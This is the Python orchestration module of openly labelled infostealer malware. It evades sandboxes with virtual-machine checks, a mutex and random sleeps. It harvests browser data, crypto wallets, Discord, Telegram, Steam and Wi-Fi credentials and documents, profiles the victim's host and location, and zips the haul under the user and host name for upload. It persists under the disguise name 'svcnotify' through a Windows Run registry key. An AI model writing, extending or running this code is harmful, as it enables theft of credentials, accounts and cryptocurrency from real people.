"""Orchestration: mutex, anti-VM, collection, archiving, delivery, persistence."""

import argparse
import ctypes
import getpass
import logging
import platform
import random
import shutil
import sys
import time
from ctypes import wintypes
from pathlib import Path

from . import (
    config, discord, docs, steam, sysinfo, telegram, upload, wallets, wifi,
)
from .browser import chromium, firefox
from .util import APPDATA, IS_WIN, TEMP, log, zip_dir

ERROR_ALREADY_EXISTS = 183
CHANNELS = {
    "documents": (config.GRAB_DOCUMENTS, docs.extract, "Documents"),
    "browsers": (config.GRAB_BROWSERS, lambda d: chromium.extract(d) or firefox.extract(d), "Browsers"),
    "wallets": (config.GRAB_WALLETS, wallets.extract, "Wallets"),
    "discord": (config.GRAB_DISCORD, discord.extract, "Discord"),
    "telegram": (config.GRAB_TELEGRAM, telegram.extract, "Telegram"),
    "steam": (config.GRAB_STEAM, steam.extract, "Steam"),
    "wifi": (config.GRAB_WIFI, wifi.extract, "Wifi"),
}


def _mutex(name=None) -> bool:
    if not IS_WIN:
        return True
    kernel32 = ctypes.windll.kernel32
    kernel32.CreateMutexW.restype = ctypes.c_void_p
    kernel32.CreateMutexW.argtypes = [ctypes.c_void_p, wintypes.BOOL, wintypes.LPCWSTR]
    handle = kernel32.CreateMutexW(None, False, name or config.MUTEX_NAME)
    if not handle:
        return True
    kernel32.GetLastError.restype = wintypes.DWORD
    return kernel32.GetLastError() != ERROR_ALREADY_EXISTS


def _persist():
    if not (IS_WIN and getattr(sys, "frozen", False)):
        log.debug("persistence skipped (not a frozen Windows build)")
        return
    target_dir = APPDATA / "svcnotify"
    target = target_dir / "svcnotify.exe"
    try:
        target_dir.mkdir(parents=True, exist_ok=True)
        shutil.copy2(sys.executable, target)
        import winreg

        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE,
        )
        winreg.SetValueEx(key, "svcnotify", 0, winreg.REG_SZ, str(target))
        winreg.CloseKey(key)
        log.info("persisted to %s", target)
    except Exception as exc:  # noqa: BLE001
        log.warning("persistence: %r", exc)


def _file_logger(directory: Path) -> Path:
    target = directory / "run.log"
    handler = logging.FileHandler(target, encoding="utf-8")
    handler.setFormatter(logging.Formatter("%(asctime)s %(levelname)-7s %(message)s"))
    logging.getLogger().addHandler(handler)
    return target


def _summary(out_dir: Path, info: dict, stats: dict) -> str:
    lines = [
        f"host={info['hostname']} user={info['username']} os={platform.system()} {platform.release()}",
        f"ip={info['network'].get('ip')} {info['network'].get('country','')} "
        f"{info['network'].get('city','')} | {info['network'].get('org','')}",
        f"cpu={info['cpu'][:60]} ram={info['ram']} av={','.join(info['av']) or '-'}",
        "",
    ]
    for channel, payload in stats.items():
        if payload:
            lines.append(f"{channel}: {payload}")
    lines.append("")
    lines.append("files:")
    for path in sorted(out_dir.rglob("*")):
        if path.is_file():
            lines.append(f"  {path.relative_to(out_dir)} ({path.stat().st_size} B)")
    text = "\n".join(lines)
    (out_dir / "summary.txt").write_text(text, encoding="utf-8", errors="replace")
    return text


def run(dry_run=False, no_upload=False, force=False, keep=False) -> dict:
    started = time.time()
    if config.ANTI_VM and not force and sysinfo.is_vm():
        log.info("VM detected, aborting")
        return {"status": "vm"}
    if not force and not _mutex():
        log.info("another instance is running")
        return {"status": "busy"}

    if config.SLEEP_MAX:
        delay = random.randint(0, config.SLEEP_MAX)
        log.info("sleeping %ds", delay)
        time.sleep(delay)

    staging = Path(TEMP) / f"st_{random.randrange(0x1000, 0xFFFF):04x}"
    out_dir = staging / "data"
    out_dir.mkdir(parents=True)
    run_log = _file_logger(staging)

    info = sysinfo.collect(out_dir)
    stats = {}
    for name, (enabled, fn, label) in CHANNELS.items():
        if not enabled:
            continue
        try:
            stats[name] = fn(out_dir / label)
        except Exception as exc:  # noqa: BLE001
            log.warning("%s failed: %r", name, exc)
            stats[name] = f"error: {exc}"

    summary = _summary(out_dir, info, stats)
    shutil.copy2(run_log, out_dir / "run.log")
    log.info("collected in %.1fs", time.time() - started)

    parts = zip_dir(out_dir, staging / f"{getpass.getuser()}@{info['hostname']}", upload.part_size())
    log.info("archive: %s", ", ".join(p.name for p in parts))

    results = {}
    if not no_upload and upload.configured():
        results = upload.deliver(parts, summary)
    elif not no_upload:
        log.info("no upload target configured, archive kept in %s", staging)

    if config.PERSIST:
        _persist()

    if not keep and config.CLEANUP and results:
        shutil.rmtree(staging, ignore_errors=True)
    else:
        log.info("kept: %s", staging)

    log.info("done in %.1fs", time.time() - started)
    return {"status": "ok", "staging": str(staging), "parts": [str(p) for p in parts], "upload": results}


def cli(argv=None):
    parser = argparse.ArgumentParser(description="infostealer")
    parser.add_argument("--dry-run", action="store_true", help="collect and zip, never upload")
    parser.add_argument("--no-upload", action="store_true", help="collect and zip, keep staging")
    parser.add_argument("--keep", action="store_true", help="keep staging directory")
    parser.add_argument("--force", action="store_true", help="ignore mutex and VM checks")
    parser.add_argument("--verbose", "-v", action="store_true")
    args = parser.parse_args(argv)

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(levelname)-7s %(message)s",
    )
    return run(
        dry_run=args.dry_run,
        no_upload=args.no_upload or args.dry_run,
        force=args.force,
        keep=args.keep or args.dry_run,
    )


if __name__ == "__main__":
    cli()
